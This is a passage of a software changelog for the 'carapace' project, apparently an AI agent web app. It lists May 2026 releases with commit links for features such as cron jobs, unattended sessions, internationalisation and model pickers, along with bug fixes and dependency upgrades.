  ([`e65ad75`](https://github.com/thiesgerken/carapace/commit/e65ad75a050a3273cdbf5a1119bbcae88cbeecbe))

- 🐛 fix: harden web presence heartbeats
  ([`25fce02`](https://github.com/thiesgerken/carapace/commit/25fce021c24af66857a1bddc96a999f127c84017))

- 🐛 fix: retain pending notification targets on clear failures
  ([`e83c201`](https://github.com/thiesgerken/carapace/commit/e83c20182c96594edc2353398f50633d135e948f))

### ♻️ Refactoring


- ♻️ refactor: derive VAPID public key from private key
  ([`a0d77b1`](https://github.com/thiesgerken/carapace/commit/a0d77b152ef9acdd71488f18e31eb1555b79f887))

## v0.117.3 (2026-05-12)


### 🐛 Bug Fixes


- 🐛 better locale detection
  ([`734543b`](https://github.com/thiesgerken/carapace/commit/734543b8de35afbcb5d55060893439f9a0265b60))

## v0.117.2 (2026-05-12)


### 💄 UI/UX


- 💄 ui: add model filtering functionality for model picker
  ([`28a594b`](https://github.com/thiesgerken/carapace/commit/28a594bfc3d31e3ec3bacf0ba82f5c39f0ade462))

### Other


- 💚 ci: update renovate configuration to include group:allNonMajor
  ([`91ef0a9`](https://github.com/thiesgerken/carapace/commit/91ef0a971eb43d68605ea61d3f5125229c27f2b0))

## v0.117.1 (2026-05-11)


### 🐛 Bug Fixes


- 🐛 fixes for mobile layout
  ([`1a47dfb`](https://github.com/thiesgerken/carapace/commit/1a47dfb47930ce866039fab3bd52beefefe8e22c))

## v0.117.0 (2026-05-11)


### ✨ Features


- ✨ feat: model pickers for jobs and sessions
  ([`0a71183`](https://github.com/thiesgerken/carapace/commit/0a71183d424c71596feff4b431f843327fbfd429))

## v0.116.0 (2026-05-11)


### ✨ Features


- ✨🔥Merge pull request #149 from thiesgerken/feature/model-slash
  ([`9537c74`](https://github.com/thiesgerken/carapace/commit/9537c74dbd82d2b670e1a36287af08e318db4d06))

- ✨🔥 feat: clean up slash commands
  ([`9537c74`](https://github.com/thiesgerken/carapace/commit/9537c74dbd82d2b670e1a36287af08e318db4d06))

- ✨ fix: correct argument matching in /model command suggestions
  ([`1d01f44`](https://github.com/thiesgerken/carapace/commit/1d01f44665d0d768776f09be5affd99b3768b1d6))

- ✨ feat: /model <role> <model> instead of /model-<role> commands
  ([`33964b6`](https://github.com/thiesgerken/carapace/commit/33964b624c7910cac3327ca4868c624d87e302d2))

### Other


- better /models slash command
  ([`8d37e5f`](https://github.com/thiesgerken/carapace/commit/8d37e5f47790d17ace15df1b925e77064b482127))

- 🔥 cleanup more slash commands
  ([`1e75277`](https://github.com/thiesgerken/carapace/commit/1e7527752a9cc1b44dc71bd2ebe53a25559e686a))

- 🔥 remove legacy slash commands for model setting
  ([`11abf1a`](https://github.com/thiesgerken/carapace/commit/11abf1ae65662e3eb370db73163bd88c2d3dba8d))

- 🔥 remove /verbose slash command in web ui
  ([`9606834`](https://github.com/thiesgerken/carapace/commit/96068342ba9f48147c7bd6fdb74c7b61799c14b1))

## v0.115.1 (2026-05-11)


### Other


- Merge pull request #146 from thiesgerken/renovate/ghcr.io-astral-sh-uv
  ([`16eed45`](https://github.com/thiesgerken/carapace/commit/16eed457e1b8b8b3dfebb2128ef2a79f3146f698))

- Merge pull request #147 from thiesgerken/renovate/ghcr.io-astral-sh-uv-python3.14-trixie-slim
  ([`60f694f`](https://github.com/thiesgerken/carapace/commit/60f694f20a1536341198b4f05b90716fe20f0008))

- Merge pull request #145 from thiesgerken/renovate/lock-file-maintenance
  ([`e9462d6`](https://github.com/thiesgerken/carapace/commit/e9462d679df8f6efbbf7dd036c3bc068e6fd4b9f))

- Merge pull request #148 from thiesgerken/renovate/pnpm-action-setup-digest
  ([`c906a03`](https://github.com/thiesgerken/carapace/commit/c906a032af9ae134d2b55ac6eb80b68f1cd73077))

### ⬆️ Dependencies


- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 841c8e6
  ([`16eed45`](https://github.com/thiesgerken/carapace/commit/16eed457e1b8b8b3dfebb2128ef2a79f3146f698))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 841c8e6
  ([`42e1ba2`](https://github.com/thiesgerken/carapace/commit/42e1ba26f0293a6d204d019d3ed9c0e4626a9909))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to f0b28d1
  ([`60f694f`](https://github.com/thiesgerken/carapace/commit/60f694f20a1536341198b4f05b90716fe20f0008))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to f0b28d1
  ([`42fda20`](https://github.com/thiesgerken/carapace/commit/42fda2051b2a0deb71457b1d2eb148a6674a9b05))

- ⬆️ chore: Lock file maintenance
  ([`e9462d6`](https://github.com/thiesgerken/carapace/commit/e9462d679df8f6efbbf7dd036c3bc068e6fd4b9f))

- ⬆️ chore: Lock file maintenance
  ([`a898cf1`](https://github.com/thiesgerken/carapace/commit/a898cf1f403ccd420a814e14b65bc5621986e76f))

- ⬆️ chore: upgrade pnpm/action-setup digest to 739bfe4
  ([`c906a03`](https://github.com/thiesgerken/carapace/commit/c906a032af9ae134d2b55ac6eb80b68f1cd73077))

- ⬆️ chore: upgrade pnpm/action-setup digest to 739bfe4
  ([`2f03ac4`](https://github.com/thiesgerken/carapace/commit/2f03ac4a52758425d5047a6cb29f9979923288f5))

## v0.115.0 (2026-05-11)


### ✨ Features


- ✨ feat: make the ui installable as a PWA
  ([`43ca221`](https://github.com/thiesgerken/carapace/commit/43ca221c7ed03a8099662fab3a2cec83282ac043))

## v0.114.2 (2026-05-11)


### 🐛 Bug Fixes


- 🐛 fix: normalize exec title fallbacks
  ([`d9f1664`](https://github.com/thiesgerken/carapace/commit/d9f16643e6604f494c95facff4296b76ffe8ceeb))

## v0.114.1 (2026-05-10)


### 🐛 Bug Fixes


- 🐛 fix: normalizeOptionalLabel to filter out empty-ish response from agent for title of exec call
  ([`aa940f2`](https://github.com/thiesgerken/carapace/commit/aa940f203566b09b8d91c810955a68aacedd8020))

## v0.114.0 (2026-05-10)


### ✨ Features


- ✨🌐Merge pull request #144 from thiesgerken/feature/i18n
  ([`6546319`](https://github.com/thiesgerken/carapace/commit/6546319a519b8694878213f9b0f95d4e2e730e37))

- ✨🌐 feat: frontend i18n
  ([`6546319`](https://github.com/thiesgerken/carapace/commit/6546319a519b8694878213f9b0f95d4e2e730e37))

### Other


- roadmap
  ([`56c99fe`](https://github.com/thiesgerken/carapace/commit/56c99feea6ac8eac8b9f3180546421707d833690))

- docs
  ([`7a57f73`](https://github.com/thiesgerken/carapace/commit/7a57f731598b6c2e1a8bf52d32582ffdcc63675e))

- fix: replace useLayoutEffect with useEffect in HomeContent for better performance
  ([`637b0a4`](https://github.com/thiesgerken/carapace/commit/637b0a4222c736b4298da283fd740ea71963663f))

- feat: add code block copy functionality with internationalization support
  ([`ce6bf22`](https://github.com/thiesgerken/carapace/commit/ce6bf22843060597d3d498dacf90444d78ecd6cc))

- more i18n
  ([`9c3ee20`](https://github.com/thiesgerken/carapace/commit/9c3ee20b47e6ce6e4a6462bc9579389540966943))

- feat: add internationalization support for new session button
  ([`34bdc5e`](https://github.com/thiesgerken/carapace/commit/34bdc5e91d7cc679e27d2a261e3c4af6b1593257))

- fix: update German translations for preferences and improve error handling in JobsView
  ([`b946830`](https://github.com/thiesgerken/carapace/commit/b9468304949dc7dd71e56ae98e98f9aca813d39e))

- fix: update HomeContent to use useLayoutEffect and include searchParamsKey
  ([`5cf545c`](https://github.com/thiesgerken/carapace/commit/5cf545c032120f33dfdbb5e6db8676c531352a69))

- further i18n
  ([`91cf87d`](https://github.com/thiesgerken/carapace/commit/91cf87d56e0fd08d800ff365c312acd64be984c0))

- i18n
  ([`e0aade6`](https://github.com/thiesgerken/carapace/commit/e0aade6ade3dd8159cdade7ce08de9bf3aa3ed2f))

- ui ux fixes
  ([`132c9c5`](https://github.com/thiesgerken/carapace/commit/132c9c5000b0e4553a40bf24453b257e61f89e50))

- Merge remote-tracking branch 'refs/remotes/origin/feature/i18n' into feature/i18n
  ([`b014fa7`](https://github.com/thiesgerken/carapace/commit/b014fa78a3ec2633db60bc86c49a5e5bb7dddec0))

- Merge branch 'main' into feature/i18n
  ([`bfac240`](https://github.com/thiesgerken/carapace/commit/bfac24088ccf5bd8f42107b5024698517aa06ca7))

## v0.113.3 (2026-05-10)


### 🐛 Bug Fixes


- 🐛 fix reuse check for Twemoji preparation
  ([`c0a91f4`](https://github.com/thiesgerken/carapace/commit/c0a91f4ed22a68c370a044b6f1f6465cef1f2c21))

## v0.113.2 (2026-05-10)


### 🐛 Bug Fixes


- 🐛 fix: replace button with span for unattended session indicator
  ([`3e1e1a9`](https://github.com/thiesgerken/carapace/commit/3e1e1a9428c7aca40717e6f8a54e6d8529a1b409))

- 🐛 fix: keep locale under settings tabs
  ([`dc23481`](https://github.com/thiesgerken/carapace/commit/dc23481e5a6857a4a24836c90c53095ae13fbfa0))

### Other


- fix: update initial active session logic based on view type
  ([`75e89d4`](https://github.com/thiesgerken/carapace/commit/75e89d4f747235dda68b78b7079d9dc51e1f9e98))

- fix: correct German translations in de.json
  ([`94f89d0`](https://github.com/thiesgerken/carapace/commit/94f89d0d51168af76df29630238f940ae0643d8d))

- fix lint issues
  ([`387905e`](https://github.com/thiesgerken/carapace/commit/387905e58251e502625b4711b65f83c277eca857))

- Merge remote-tracking branch 'origin/main' into feature/i18n
  ([`1201178`](https://github.com/thiesgerken/carapace/commit/12011788cc37001bd9d0f098b6a9aede02f95a9a))

- ideas
  ([`23c2214`](https://github.com/thiesgerken/carapace/commit/23c221421dddef81c8388eba14144e26d3f43a69))

## v0.113.1 (2026-05-10)


### ✨ Features


- ✨Merge pull request #141 from thiesgerken/feature/favicon-version
  ([`9aab266`](https://github.com/thiesgerken/carapace/commit/9aab26632f1d76e76bcd5d500885556d4c478098))

- ✨ style: favicon + add version display
  ([`9aab266`](https://github.com/thiesgerken/carapace/commit/9aab26632f1d76e76bcd5d500885556d4c478098))

### Other


- Merge branch 'main' into feature/favicon-version
  ([`75a45c5`](https://github.com/thiesgerken/carapace/commit/75a45c583ed37b9cd4d847c09442bd748aaaebb3))

- Merge pull request #143 from thiesgerken/renovate/pnpm-11.x
  ([`7d90d33`](https://github.com/thiesgerken/carapace/commit/7d90d33247b0e1837a8b5bd71d036a12142fa825))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.0.8
  ([`7d90d33`](https://github.com/thiesgerken/carapace/commit/7d90d33247b0e1837a8b5bd71d036a12142fa825))

- ⬆️ chore: upgrade pnpm to 11.0.8
  ([`800504e`](https://github.com/thiesgerken/carapace/commit/800504e5774f172a505f3d0bee4ec75401b660c7))

## v0.113.0 (2026-05-10)


### ✨ Features


- ✨Merge pull request #140 from thiesgerken/feature/cron
  ([`649e117`](https://github.com/thiesgerken/carapace/commit/649e117de85d7ea943ebf3c9d6296406445d6ef2))

- ✨ feat: add (cron)jobs
  ([`649e117`](https://github.com/thiesgerken/carapace/commit/649e117de85d7ea943ebf3c9d6296406445d6ef2))

### 🐛 Bug Fixes


- 🐛 fix: address follow-up review comments
  ([`b94d293`](https://github.com/thiesgerken/carapace/commit/b94d293643f3cc7d5f7b45a2da8ebdbf2ccba5a7))

- 🐛 fix: address remaining frontend review comments
  ([`4835dca`](https://github.com/thiesgerken/carapace/commit/4835dca780392154b84f4243c190fdf15ee54a01))

## v0.112.4 (2026-05-09)


### ✨ Features


- ✨ feat: add frontend i18n foundation
  ([`6d1dab3`](https://github.com/thiesgerken/carapace/commit/6d1dab3c19f82e4adf378bfd914dd6c71445676e))

- ✨ feat: update document title based on active session and view
  ([`2f63122`](https://github.com/thiesgerken/carapace/commit/2f63122ec26fddc66f28b07558bfb9d87e79c19c))

- ✨ feat: improve job run data and jobs ui
  ([`96afbba`](https://github.com/thiesgerken/carapace/commit/96afbbaea991259a059df45d08e33c6cd35ccc0f))

- ✨ feat: add (cron)jobs
  ([`9372a01`](https://github.com/thiesgerken/carapace/commit/9372a01822360ba86e20e2c923d94e7b0c4ad35d))

### Other


- Merge remote-tracking branch 'origin/feature/cron' into feature/favicon-version
  ([`d0de72c`](https://github.com/thiesgerken/carapace/commit/d0de72c1ecece7c7b7f202e8a569231911aea205))

- add timezone support for cron job triggers and corresponding tests
  ([`3e39444`](https://github.com/thiesgerken/carapace/commit/3e39444cfc3606b65ee3f065eb447a98d2eff02e))

- fix twemoji setup
  ([`02186f5`](https://github.com/thiesgerken/carapace/commit/02186f562c019dc55a86ef6e7864fd510e9171d4))

- pnpm update
  ([`c2a6a99`](https://github.com/thiesgerken/carapace/commit/c2a6a996c9f3a4ed76bb767303613fd3f407236a))

- fix hash
  ([`0b24400`](https://github.com/thiesgerken/carapace/commit/0b244007bfbd3529c50d76c3eb02d889c9098bea))

- improve job UI
  ([`29888ba`](https://github.com/thiesgerken/carapace/commit/29888ba7e015b4d3f4c6409bb844ecf35790019c))

- better timestamps for the agent
  ([`001e1da`](https://github.com/thiesgerken/carapace/commit/001e1da7f379947d6ca257eb7bd1f993820a3771))

- fix tests
  ([`b290c77`](https://github.com/thiesgerken/carapace/commit/b290c77dd9a9a9825218440ab86af000237c0989))

- improve job prompts
  ([`6c0288f`](https://github.com/thiesgerken/carapace/commit/6c0288fc2596443b54109fa0fd0e6585e063d04e))

- ui: add a nice cron display
  ([`de86dfd`](https://github.com/thiesgerken/carapace/commit/de86dfdcd85e1df2da6d1263699cb0455302196c))

- Add aria-labels to buttons in Sidebar for improved accessibility
  ([`1f018d1`](https://github.com/thiesgerken/carapace/commit/1f018d12b57695e6af723c77f67d6856513acfda))

- Merge branch 'feature/cron' into feature/favicon-version
  ([`7328d8e`](https://github.com/thiesgerken/carapace/commit/7328d8ee2a38ec6dcaa2d40b628e0634386241bd))

- Merge remote-tracking branch 'origin/main' into feature/cron
  ([`ec1b2db`](https://github.com/thiesgerken/carapace/commit/ec1b2db238c4048503c73b5ff988d1f40273bc1f))

- Merge pull request #138 from thiesgerken/renovate/ghcr.io-astral-sh-uv-python3.14-trixie-slim
  ([`b323d50`](https://github.com/thiesgerken/carapace/commit/b323d50779d5970cffaf1797ca9bb993ff7f9110))

- Merge pull request #136 from thiesgerken/renovate/debian-trixie-20260505
  ([`3b99732`](https://github.com/thiesgerken/carapace/commit/3b997320324798925c960907045a6275c385c2b9))

- Merge pull request #137 from thiesgerken/renovate/ghcr.io-astral-sh-uv
  ([`7fe4192`](https://github.com/thiesgerken/carapace/commit/7fe419202ae22f346900cdeec9e987e99e72ff62))

- Merge pull request #139 from thiesgerken/renovate/pnpm-action-setup-digest
  ([`10b5dcf`](https://github.com/thiesgerken/carapace/commit/10b5dcf7320ef369bb9441a810d66206bd3e2f57))

- Merge pull request #142 from thiesgerken/renovate/redis-8-alpine
  ([`ff7aa7e`](https://github.com/thiesgerken/carapace/commit/ff7aa7e0d75dc7f0ffa53e52bbec4b65e342cc60))

- favicon
  ([`def5d78`](https://github.com/thiesgerken/carapace/commit/def5d78e2ec8bd0dc366be11cadc0b4018170a1d))

- Merge branch 'feature/cron' into feature/favicon-version
  ([`4bc8e0e`](https://github.com/thiesgerken/carapace/commit/4bc8e0e86871066787eedc1a3f57d833b9b2fc35))

- add route
  ([`dfc5ba6`](https://github.com/thiesgerken/carapace/commit/dfc5ba63be2edba4eecab8502bec0c59bb5b13da))

- add version display
  ([`88068af`](https://github.com/thiesgerken/carapace/commit/88068af68dc7da052b603a6994ea34b204c18868))

- 🎨 style: update turtle favicon
  ([`ec45484`](https://github.com/thiesgerken/carapace/commit/ec45484696b546c322859be2aa230bdef1866443))

- ui for cronjobs
  ([`7ab651c`](https://github.com/thiesgerken/carapace/commit/7ab651c1bc31487f66c0201911aa586255e80f47))

- add scheduler service
  ([`72f3da5`](https://github.com/thiesgerken/carapace/commit/72f3da548aff321049dbdd8fd154a4284985ccfa))

- docs: update roadmap to include new features and remove memory section
  ([`13e8e43`](https://github.com/thiesgerken/carapace/commit/13e8e432c787064acce23b28caba6a4805c2d40e))

### ♻️ Refactoring


- ♻️ refactor: drop dead CARAPACE_VERSION fallback and test /api/meta
  ([`52d2b3a`](https://github.com/thiesgerken/carapace/commit/52d2b3a4add9ad78e3a0c59810fe66500b8fb0f4))

### ⬆️ Dependencies


- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to 4ec5872
  ([`b323d50`](https://github.com/thiesgerken/carapace/commit/b323d50779d5970cffaf1797ca9bb993ff7f9110))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to 4ec5872
  ([`8b54e0d`](https://github.com/thiesgerken/carapace/commit/8b54e0d70157efd24780b3f5b7c13e346c22c821))

- ⬆️ chore: upgrade debian:trixie-20260505 Docker digest to e2d08da
  ([`3b99732`](https://github.com/thiesgerken/carapace/commit/3b997320324798925c960907045a6275c385c2b9))

- ⬆️ chore: upgrade debian:trixie-20260505 Docker digest to e2d08da
  ([`1943b32`](https://github.com/thiesgerken/carapace/commit/1943b32de4cbd7d899e6d31c00c6f77c3d78def9))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 3a59a3c
  ([`7fe4192`](https://github.com/thiesgerken/carapace/commit/7fe419202ae22f346900cdeec9e987e99e72ff62))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 3a59a3c
  ([`3f78150`](https://github.com/thiesgerken/carapace/commit/3f78150ef7cbcce93862aa81c298f9687e957266))

- ⬆️ chore: upgrade pnpm/action-setup digest to 91ab88e
  ([`10b5dcf`](https://github.com/thiesgerken/carapace/commit/10b5dcf7320ef369bb9441a810d66206bd3e2f57))

- ⬆️ chore: upgrade pnpm/action-setup digest to 91ab88e
  ([`bc6c72e`](https://github.com/thiesgerken/carapace/commit/bc6c72eec5277a5407fb4bf7528ffd028b873e2f))

- ⬆️ chore: upgrade redis:8-alpine Docker digest to d146f83
  ([`ff7aa7e`](https://github.com/thiesgerken/carapace/commit/ff7aa7e0d75dc7f0ffa53e52bbec4b65e342cc60))

- ⬆️ chore: upgrade redis:8-alpine Docker digest to d146f83
  ([`a2c84a1`](https://github.com/thiesgerken/carapace/commit/a2c84a1a709b4d6b1b4cb1a44f847979c94f1757))

### 🐛 Bug Fixes


- 🐛 fix: auto-generate Job ID from name input and prevent running unsaved jobs
  ([`83a556c`](https://github.com/thiesgerken/carapace/commit/83a556c35a9f2e9b5338bd098c7ff00259f06cd2))

- 🐛 fix: avoid duplicate cron boundary runs
  ([`939f7ae`](https://github.com/thiesgerken/carapace/commit/939f7ae710f989332325fe23b3e585b2a5d677ec))

- 🐛 fix: address jobs review comments
  ([`a3d1433`](https://github.com/thiesgerken/carapace/commit/a3d1433b4e55e321099b66ba9ad460ee1f677982))

### 💄 UI/UX


- 💄 style: polish sidebar navigation
  ([`bf1866a`](https://github.com/thiesgerken/carapace/commit/bf1866aa6fdd2e368445c3854e0fb86544a244b0))

## v0.112.3 (2026-05-08)


### Other


- Merge pull request #130 from thiesgerken/renovate/redis-8.x
  ([`0c8226b`](https://github.com/thiesgerken/carapace/commit/0c8226b6dba02ddbe0472474ebbcec3c0fa2e9fe))

- Merge pull request #132 from thiesgerken/renovate/pnpm-11.x
  ([`a53a884`](https://github.com/thiesgerken/carapace/commit/a53a88426d4518b022f0b5fdf5b699362298b6c9))

- Merge pull request #131 from thiesgerken/renovate/redis-7.x
  ([`8008168`](https://github.com/thiesgerken/carapace/commit/800816818ef9567de320a5c6592d434a9f79285e))

- fix: cast ping method to Awaitable for proper type handling
  ([`706a28f`](https://github.com/thiesgerken/carapace/commit/706a28fb0b4820c583ebfa82173ab5964467f2bd))

- Merge branch 'main' into renovate/redis-7.x
  ([`cf7c126`](https://github.com/thiesgerken/carapace/commit/cf7c12665dedb09db6e993d6025b1aecfe45ad2f))

### ⬆️ Dependencies


- ⬆️ chore: upgrade redis Docker tag to v8
  ([`0c8226b`](https://github.com/thiesgerken/carapace/commit/0c8226b6dba02ddbe0472474ebbcec3c0fa2e9fe))

- ⬆️ chore: upgrade redis Docker tag to v8
  ([`21ca6b8`](https://github.com/thiesgerken/carapace/commit/21ca6b80b35eb4fb4329a23cf543ca228b74cc16))

- ⬆️ chore: upgrade pnpm to 11.0.6
  ([`a53a884`](https://github.com/thiesgerken/carapace/commit/a53a88426d4518b022f0b5fdf5b699362298b6c9))

- ⬆️ chore: upgrade pnpm to 11.0.6
  ([`3f1c6f6`](https://github.com/thiesgerken/carapace/commit/3f1c6f631f98e3107417f71dcf08ee9490d9e5d7))

- ⬆️ chore: upgrade redis to 7.4.0
  ([`8008168`](https://github.com/thiesgerken/carapace/commit/800816818ef9567de320a5c6592d434a9f79285e))

- ⬆️ chore: upgrade redis to 7.4.0
  ([`0c609a9`](https://github.com/thiesgerken/carapace/commit/0c609a96d68b1679065931c2e1d285f992b5408a))

## v0.112.2 (2026-05-08)


### Other


- Merge pull request #128 from thiesgerken/renovate/pin-dependencies
  ([`1cbd5f8`](https://github.com/thiesgerken/carapace/commit/1cbd5f8ed70ebdcc2ffe5fb40bfc2bdc01faab9d))

- Merge branch 'main' into renovate/pin-dependencies
  ([`a390f6a`](https://github.com/thiesgerken/carapace/commit/a390f6a357ec0b9e6cc170a9e0ba5205b3194716))

- Merge pull request #135 from thiesgerken/renovate/debian-13.x
  ([`87f9559`](https://github.com/thiesgerken/carapace/commit/87f955903fdf19ff868a438e1ca78958f9e84260))

- Merge pull request #133 from thiesgerken/renovate/pnpm-10.x
  ([`20cd320`](https://github.com/thiesgerken/carapace/commit/20cd320c70734ac3b5dc6f0bb27e1e0e24c38096))

- Merge branch 'main' into renovate/pnpm-10.x
  ([`8e69c59`](https://github.com/thiesgerken/carapace/commit/8e69c59250b6229b7d91e5792119e104961547b4))

### ⬆️ Dependencies


- ⬆️ chore: Pin redis Docker tag to 9de7101
  ([`1cbd5f8`](https://github.com/thiesgerken/carapace/commit/1cbd5f8ed70ebdcc2ffe5fb40bfc2bdc01faab9d))

- ⬆️ chore: Pin redis Docker tag to 9de7101
  ([`dd8fdc0`](https://github.com/thiesgerken/carapace/commit/dd8fdc01349cec0dc0148a57563db108382073e7))

- ⬆️ chore: upgrade debian Docker tag to trixie-20260505
  ([`87f9559`](https://github.com/thiesgerken/carapace/commit/87f955903fdf19ff868a438e1ca78958f9e84260))

- ⬆️ chore: upgrade debian Docker tag to trixie-20260505
  ([`39589bc`](https://github.com/thiesgerken/carapace/commit/39589bc27ca688160777d86276d15ea970817f9f))

- ⬆️ chore: upgrade pnpm to 10.33.3
  ([`20cd320`](https://github.com/thiesgerken/carapace/commit/20cd320c70734ac3b5dc6f0bb27e1e0e24c38096))

## v0.112.1 (2026-05-08)


### Other


- Merge pull request #127 from thiesgerken/renovate/ghcr.io-astral-sh-uv-python3.14-trixie-slim
  ([`0f13148`](https://github.com/thiesgerken/carapace/commit/0f13148a49ae514566ccfeed12c097e32fa0a8b6))

- Merge pull request #126 from thiesgerken/renovate/ghcr.io-astral-sh-uv
  ([`3aff610`](https://github.com/thiesgerken/carapace/commit/3aff61077c9732797fea8af04d49fe2deb0d47da))

- Merge pull request #125 from thiesgerken/renovate/pnpm-action-setup-digest
  ([`b3face9`](https://github.com/thiesgerken/carapace/commit/b3face934957324b521a5577731ddda3e774bd40))

- Merge pull request #129 from thiesgerken/renovate/docker.io-library-redis-8.x
  ([`3af0e25`](https://github.com/thiesgerken/carapace/commit/3af0e25f69b91399c1064ba74aaa930dcdddfba2))

### ⬆️ Dependencies


- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to 3e70f58
  ([`0f13148`](https://github.com/thiesgerken/carapace/commit/0f13148a49ae514566ccfeed12c097e32fa0a8b6))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv:python3.14-trixie-slim Docker digest to 3e70f58
  ([`b761294`](https://github.com/thiesgerken/carapace/commit/b761294bca7794e390d0bbc9fe30b781c7893c8e))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 798712e
  ([`3aff610`](https://github.com/thiesgerken/carapace/commit/3aff61077c9732797fea8af04d49fe2deb0d47da))

- ⬆️ chore: upgrade ghcr.io/astral-sh/uv Docker digest to 798712e
  ([`4adb946`](https://github.com/thiesgerken/carapace/commit/4adb94659e650a0c652a4e0e906dd00200b1c252))

- ⬆️ chore: upgrade pnpm/action-setup digest to 8912a91
  ([`b3face9`](https://github.com/thiesgerken/carapace/commit/b3face934957324b521a5577731ddda3e774bd40))

- ⬆️ chore: upgrade pnpm/action-setup digest to 8912a91
  ([`22695d2`](https://github.com/thiesgerken/carapace/commit/22695d2d98a4b6f75d972a10deb3ff34290fd457))

- ⬆️ chore: upgrade docker.io/library/redis Docker tag to v8
  ([`3af0e25`](https://github.com/thiesgerken/carapace/commit/3af0e25f69b91399c1064ba74aaa930dcdddfba2))

- ⬆️ chore: upgrade docker.io/library/redis Docker tag to v8
  ([`3185041`](https://github.com/thiesgerken/carapace/commit/3185041f43722aa62d112406e207e125339c37dc))

## v0.112.0 (2026-05-08)


### 🐛 Bug Fixes


- 🐛Merge pull request #134 from thiesgerken/fix/ci-builds
  ([`993caf7`](https://github.com/thiesgerken/carapace/commit/993caf787e383846f61d1bcec18447f4ab2617a1))

- 🐛 fix(ci): add pnpm workspace configuration for sharp and unrs-resolver builds
  ([`993caf7`](https://github.com/thiesgerken/carapace/commit/993caf787e383846f61d1bcec18447f4ab2617a1))

- 🐛 fix(ci): add pnpm workspace configuration for sharp and unrs-resolver builds
  ([`5cdb400`](https://github.com/thiesgerken/carapace/commit/5cdb400128328f008d5331e5f2fbbd4cf0cdc4c2))

- 🐛 fix: paginate CLI session listing
  ([`a11ffae`](https://github.com/thiesgerken/carapace/commit/a11ffae40f4028834843cdb843f21b26218bd00b))

- 🐛 fix: address session list review comments
  ([`0d8eb92`](https://github.com/thiesgerken/carapace/commit/0d8eb92f307539295533c91757c1a03aca587e52))

### Other


- fix(ci): include pnpm-workspace.yaml in Dockerfile for build context
  ([`71ff82f`](https://github.com/thiesgerken/carapace/commit/71ff82f46b5e9daddd8f61c2a5538d022f70b8e1))

- Merge pull request #124 from thiesgerken/renovate/lock-file-maintenance
  ([`1d6fd06`](https://github.com/thiesgerken/carapace/commit/1d6fd06937aaf62a16e95c803da9187dd0b60e39))

- fix: normalize unattended history with thinking parts and update final status handling
  ([`fb2c12a`](https://github.com/thiesgerken/carapace/commit/fb2c12a56f5ec84b4a19853c96e50df222f65a73))

- wire final messages to UI and show them
  ([`004302d`](https://github.com/thiesgerken/carapace/commit/004302d91a5a3ea12eeb5d4f7d2436a69e5c954e))

- Merge branch 'main' into feat/unattended-session-mode
  ([`2c96e5c`](https://github.com/thiesgerken/carapace/commit/2c96e5ca46473014b2294b269a37d166edd6e226))

- cache more stuff about sessions
  ([`5395ee4`](https://github.com/thiesgerken/carapace/commit/5395ee4e440e93b9ee2860fdaf6fc4a5e77ae82b))

  Co-authored-by: Copilot <copilot@github.com>

- fix lint issues
  ([`cdfb6b0`](https://github.com/thiesgerken/carapace/commit/cdfb6b03fb4e8f95a6fcdb4ca51da4a26250ce2f))

  Co-authored-by: Copilot <copilot@github.com>

- 💚 run tests in ci
  ([`9160bc2`](https://github.com/thiesgerken/carapace/commit/9160bc2615ec686be71804b422b3424c8bc5b180))

- setup pyright correctly
  ([`b11fc20`](https://github.com/thiesgerken/carapace/commit/b11fc2012cb3ac5d911d9573141b49a29e762ac7))

### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`1d6fd06`](https://github.com/thiesgerken/carapace/commit/1d6fd06937aaf62a16e95c803da9187dd0b60e39))

- ⬆️ chore: Lock file maintenance
  ([`d39c370`](https://github.com/thiesgerken/carapace/commit/d39c370d7048e7ddc43ff9fc84edda3f37f8b127))

- ⬆️ chore: upgrade pnpm to 10.33.3
  ([`df394ff`](https://github.com/thiesgerken/carapace/commit/df394ffc006221e7e1b91ab4e111a0a9d083494a))

### ✨ Features


- ✨Merge pull request #123 from thiesgerken/feat/unattended-session-mode
  ([`f068d72`](https://github.com/thiesgerken/carapace/commit/f068d7290c0e6b7e2959f8363db41da123d9a72b))

- ✨ feat: Add unattended session mode
  ([`f068d72`](https://github.com/thiesgerken/carapace/commit/f068d7290c0e6b7e2959f8363db41da123d9a72b))

- ✨ feat: enhance ChatView and Sidebar with unattended session indicators and update NewSessionButton integration
  ([`601a236`](https://github.com/thiesgerken/carapace/commit/601a236811ac25f846262a5721ff76c76024a0f7))

- ✨ feat: add NewSessionButton component for creating sessions
  ([`f2d6d9d`](https://github.com/thiesgerken/carapace/commit/f2d6d9d63b84ec09fd15e1c0f2d29ff621e2f10d))

- ✨ feat: add unattended session mode
  ([`4e62129`](https://github.com/thiesgerken/carapace/commit/4e62129329ff62438790c0b864cb0fbb9a2cff79))

- ✨Merge pull request #122 from thiesgerken/feat/session-list-infinite-loading
  ([`6f13334`](https://github.com/thiesgerken/carapace/commit/6f13334842f2ea5c36660dceb67e883e30f9b2cb))

- ✨ feat: Paginate session list loading in the web UI
  ([`6f13334`](https://github.com/thiesgerken/carapace/commit/6f13334842f2ea5c36660dceb67e883e30f9b2cb))

- ✨ feat: add logging for disk read operations in SessionManager
  ([`f53f9ef`](https://github.com/thiesgerken/carapace/commit/f53f9ef136b12d899f323c37a99d31a090d6a052))

  Co-authored-by: Copilot <copilot@github.com>

- ✨ feat: cache session list in redis
  ([`9776618`](https://github.com/thiesgerken/carapace/commit/97766185da31e3c085a89da40f6d7e015d2e6891))

  Co-authored-by: Copilot <copilot@github.com>

### ♻️ Refactoring


- ♻️ refactor: avoid duplicate session state loads
  ([`60a0ad7`](https://github.com/thiesgerken/carapace/commit/60a0ad75809c1361a0c37d802aa4224f196baa14))

